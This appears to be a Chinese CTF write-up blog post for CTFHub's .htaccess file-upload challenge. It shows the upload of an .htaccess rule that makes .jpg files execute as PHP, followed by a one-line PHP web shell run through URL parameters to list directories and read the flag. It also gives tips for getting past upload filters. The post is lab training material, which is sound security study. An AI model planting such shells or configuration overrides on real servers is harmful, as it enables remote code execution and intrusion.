---
layout: post
title: CTFHub文件上传htaccessWriteup
date: "2026-12-02 13:50:00 +0800"
categories: [CTF, CTFHub, Web]
tags: [ctfhub, upload, web]
---

## 一、学习环境

- 靶机：CTFHub技能树文件上传htaccess
- 地址：http://challenge-4a3749761eeb572f.sandbox.ctfhub.com:10800
- 本地环境：OWASP BWA，192.168.216.129

## 二、题目信息

- 平台：CTFHub
- 题型：Web，文件上传
- 考点：htaccess配置文件、扩展名映射、二次上传

## 三、解题思路

这题的逻辑是：php后缀被拦，其它后缀能传但不执行。

突破口在Apache的htaccess文件。它放在目录里就能改变这个目录的解析规则，比如让jpg后缀按php执行。

做法是两次上传：先传规则，再传马。第二次的马用jpg后缀，服务端放行，Apache按规则把它当php跑。

## 四、解题步骤

1、确认php被拦。传shell.php，提示不允许。

2、传规则文件。文件名写.htaccess，内容一行：

```
AddType application/x-httpd-php .jpg
```

3、传马。文件名写shell.jpg，内容是`<?php system($_GET["c"]); ?>`。

4、访问验证：

```
http://靶机/upload/shell.jpg?c=id
```

返回uid=33，说明jpg被当php执行了。

5、列目录找flag：

```
http://靶机/upload/shell.jpg?c=ls /var/www/html
```

6、cat随机名flag文件，提交flag。

## 五、踩坑记录

**坑一：只写AddType不生效**

现象：htaccess传上去了，jpg还是不执行。

原因：有的环境需要同时声明处理器，或者被AllowOverride限制。

解决：换SetHandler写法，如`SetHandler application/x-httpd-php`，或者确认目录允许覆盖配置。

**坑二：htaccess被拦**

现象：传.htaccess提示不允许。

原因：部分环境专门拦点开头的文件。

解决：先试`htaccess`不带点，或者利用其他解析漏洞，这题直接传点开头即可。

**坑三：马传上去访问404**

现象：路径拼错，请求不到文件。

原因：上传目录带多层，回显里会给相对路径。

解决：严格按回显的路径拼URL。

## 六、问题与解答

**问：htaccess是什么。**

答：Apache的目录级配置文件，放在哪个目录就管哪个目录，能改重定向、错误页、扩展名映射、访问控制。

**问：为什么要两次上传。**

答：规则得先落地，后面传的文件才按新规则解析。顺序反了就没效果。

**问：这招通用吗。**

答：只对Apache加AllowOverride开启的环境有效，Nginx不认htaccess。

## 七、总结

1、php被拦时，先想有没有办法改变服务端的解析规则。
2、htaccess是Apache环境下的经典解法，两次上传，先规则后马。
3、传完一定要访问验证，别假设成功。
4、拿shell后的流程和无验证那道完全一样。
